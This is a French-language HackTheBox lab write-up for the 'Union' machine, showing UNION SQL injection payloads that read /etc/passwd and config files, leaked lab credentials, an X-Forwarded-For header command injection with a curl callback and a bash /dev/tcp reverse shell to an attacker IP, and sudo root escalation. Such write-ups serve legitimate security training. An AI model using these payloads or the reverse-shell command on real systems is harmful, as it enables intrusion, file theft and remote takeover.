---
description: >-
  Union HackTheBox Medium Linux machine writeup covering SQLI (SQL Injection) - UNION Injection, SQLI - Read Files, HTTP Header Command Injection - X-FORWARDED-FOR [RCE], and abusing sudoers privilege [privilege escalation], with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Union HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/Union" %}

{% hint style="warning" %}
**Skills:**

* SQLI (SQL Injection) - UNION Injection
* SQLI - Read Files
* HTTP Header Command Injection - X-FORWARDED-FOR \[RCE]
* Abusing sudoers privilege \[Privilege Escalation]
{% endhint %}

## Reconnaissance

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (2737).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (2738).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS -n -Pn -vvv --min-rate 5000 10.10.11.128 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2739).png" alt=""><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le clipboard (80)

```bash
nmap -sCV -p80 10.10.11.128 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2740).png" alt=""><figcaption></figcaption></figure>

### Port 80 - HTTP

<figure><img src="../../../.gitbook/assets/image (2741).png" alt=""><figcaption></figcaption></figure>

### Énumération de Fichiers

avec gobusteron va faire une enumeration de fichier avec extensions php

```bash
gobuster dir -u http://10.10.11.128 -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 200 -x php,txt
```

il y a deux fichiers qui ne sont pas accesible depuis l'exterrieurs (config.php et firewall.php)

<figure><img src="../../../.gitbook/assets/image (2749).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2750).png" alt=""><figcaption></figcaption></figure>

Index.php si on ajoute un nom dans le formulaire il s'afiche a la reponse

<figure><img src="../../../.gitbook/assets/image (2742).png" alt=""><figcaption></figcaption></figure>

le fichier challenge nous demande une flag

<figure><img src="../../../.gitbook/assets/image (2762).png" alt=""><figcaption></figcaption></figure>

## Vulnerability SQLI - UNION Injection

Nous interceptons la requête avec Burp Suite et altérons la variable `player` :

<figure><img src="../../../.gitbook/assets/image (2743).png" alt=""><figcaption></figcaption></figure>

```sql
jordan' union select database()-- -
```

Le nom de la base de données est `november`.

<figure><img src="../../../.gitbook/assets/image (2744).png" alt=""><figcaption></figcaption></figure>

Pour lister toutes les bases de données :

```sql
jordan' union select group_concat(schema_name) from information_schema.schemata-- -
```

Résultat : `mysql,information_schema,performance_schema,sys, november`

<figure><img src="../../../.gitbook/assets/image (2745).png" alt=""><figcaption></figcaption></figure>

Lister les tables de `november` :

```sql
jordan' union select group_concat(table_name) from information_schema.tables where table_schema='november'-- -
```

<figure><img src="../../../.gitbook/assets/image (2746).png" alt=""><figcaption></figcaption></figure>

Lister les colonnes de la table `players` :

```sql
jordan' union select group_concat(column_name) from information_schema.columns where table_schema='november' and table_name='players' -- -
```

Colonnes trouvées : `player`

<figure><img src="../../../.gitbook/assets/image (2747).png" alt=""><figcaption></figcaption></figure>

**Extraction des Données Utilisateur**

```sql
jordan' union select group_concat(player,':') from players-- -
```

Players trouvées : `ippsec,celesian,big0us,luska,tinyboy`

<figure><img src="../../../.gitbook/assets/image (2748).png" alt=""><figcaption></figcaption></figure>

Extraction du flag :

```sql
jordan' union select group_concat(column_name) from information_schema.columns where table_schema='november' and table_name='flag' -- -
```

<figure><img src="../../../.gitbook/assets/image (2764).png" alt=""><figcaption></figcaption></figure>

```sql
jordan' union select group_concat(one,':') from flag-- -
```

<figure><img src="../../../.gitbook/assets/image (2763).png" alt=""><figcaption></figcaption></figure>

* Flag trouvé : `UHC{F1rst_5tep_2_Qualify}`

## **SQLI - Read Files**

Lecture de `/etc/passwd` :

```sql
jordan' union select load_file('/etc/passwd');-- -
```

Nous trouvons un utilisateur `uhc`.

<figure><img src="../../../.gitbook/assets/image (2751).png" alt=""><figcaption></figcaption></figure>

### Flag user.txt

Lecture de `user.txt` :

```sql
jordan' union select load_file('/home/uhc/user.txt');-- -
```

<figure><img src="../../../.gitbook/assets/image (2759).png" alt=""><figcaption></figcaption></figure>

Lecture de `config.php`, nous trouvons les identifiants de la base de données :

<figure><img src="../../../.gitbook/assets/image (2761).png" alt=""><figcaption></figcaption></figure>

<pre class="language-sql"><code class="lang-sql">$servername = "127.0.0.1";
$username = "uhc";
$password = "uhc-11qual-global-pw";
<strong>$dbname = "november"
</strong></code></pre>

Lecture de `firewall.php`, nous comprenons que soumettre le flag ouvre le port SSH :

```sql

jordan' union select load_file('/var/www/html/firewall.php');-- -
```

<figure><img src="../../../.gitbook/assets/image (2765).png" alt=""><figcaption></figcaption></figure>

Nous soumettons le flag : `UHC{F1rst_5tep_2_Qualify}`.

<figure><img src="../../../.gitbook/assets/image (2766).png" alt=""><figcaption></figcaption></figure>

Le port 22 est maintenant ouvert.<br>

<figure><img src="../../../.gitbook/assets/image (2767).png" alt=""><figcaption></figcaption></figure>

### Connexion SSH

Nous utilisons les identifiants trouvés pour nous connecter :

```bash
ssh uhc@10.10.11.128

uhc-11qual-global-pw
```

<figure><img src="../../../.gitbook/assets/image (2768).png" alt=""><figcaption></figcaption></figure>

## **Privilege Escalation**

### HTTP Header Command Injection - X-FORWARDED-FOR \[RCE]

Si on observe le fichier `firewall.php`, on remarque qu'il récupère l'en-tête `HTTP_X_FORWARDED_FOR` et l'utilise avec `sudo` pour exécuter une commande :

```php
  if (isset($_SERVER['HTTP_X_FORWARDED_FOR'])) {
    $ip = $_SERVER['HTTP_X_FORWARDED_FOR'];
  } else {
    $ip = $_SERVER['REMOTE_ADDR'];
  };
  system("sudo /usr/sbin/iptables -A INPUT -s " . $ip . " -j ACCEPT");
?>
```

<figure><img src="../../../.gitbook/assets/image (2752).png" alt=""><figcaption></figcaption></figure>

Étant donné que cette variable est contrôlable via une requête HTTP, nous pouvons injecter une commande arbitraire.

**rxploitation**

Comme il s'agit d'un en-tête HTTP, nous pouvons injecter une commande, par exemple en utilisant `curl` pour contacter notre serveur web.

**Mise en place d'un serveur web :**

```bash
python3 -m http.server 80
```

**Commande d'injection avec `curl` :**

{% code overflow="wrap" %}
```bash
curl -X GET -H 'X-FORWARDED-FOR: ;curl http://10.10.14.47/test;' --cookie "PHPSESSID=nc6hmrro5f449k38k2l6u4vcd3" 'http://10.10.11.128/firewall.php'
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (2753).png" alt=""><figcaption></figcaption></figure>

**Reverse Shell**

**Écoute sur le port 443 :**

```bash
nc -nlvp 443
```

**Commande pour obtenir un shell distant :**

{% code overflow="wrap" %}
```bash
curl -X GET -H 'X-FORWARDED-FOR: ;bash -c "bash -i >&/dev/tcp/10.10.14.47/443 0>&1";' --cookie "PHPSESSID=nc6hmrro5f449k38k2l6u4vcd3" 'http://10.10.11.128/firewall.php'
```
{% endcode %}

Une fois connecté, nous sommes l'utilisateur `www-data`.

<figure><img src="../../../.gitbook/assets/image (2754).png" alt=""><figcaption></figcaption></figure>

#### Traitement Terminal

```bash
script /dev/null -c bash
#contrôle Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

### SUDO - (ALL:ALL)

Avec la commande suivante, nous vérifions les permissions `sudo` :

```bash
sudo -l 
```

<figure><img src="../../../.gitbook/assets/image (2755).png" alt=""><figcaption></figcaption></figure>

Si nous voyons que `www-data` peut exécuter n'importe quelle commande en tant que n'importe quel utilisateur (`(ALL : ALL) ALL`), nous pouvons alors exécuter un shell root avec :

```bash
sudo /bin/bash -p
```

<figure><img src="../../../.gitbook/assets/image (2756).png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../../.gitbook/assets/image (2757).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2758).png" alt=""><figcaption></figcaption></figure>
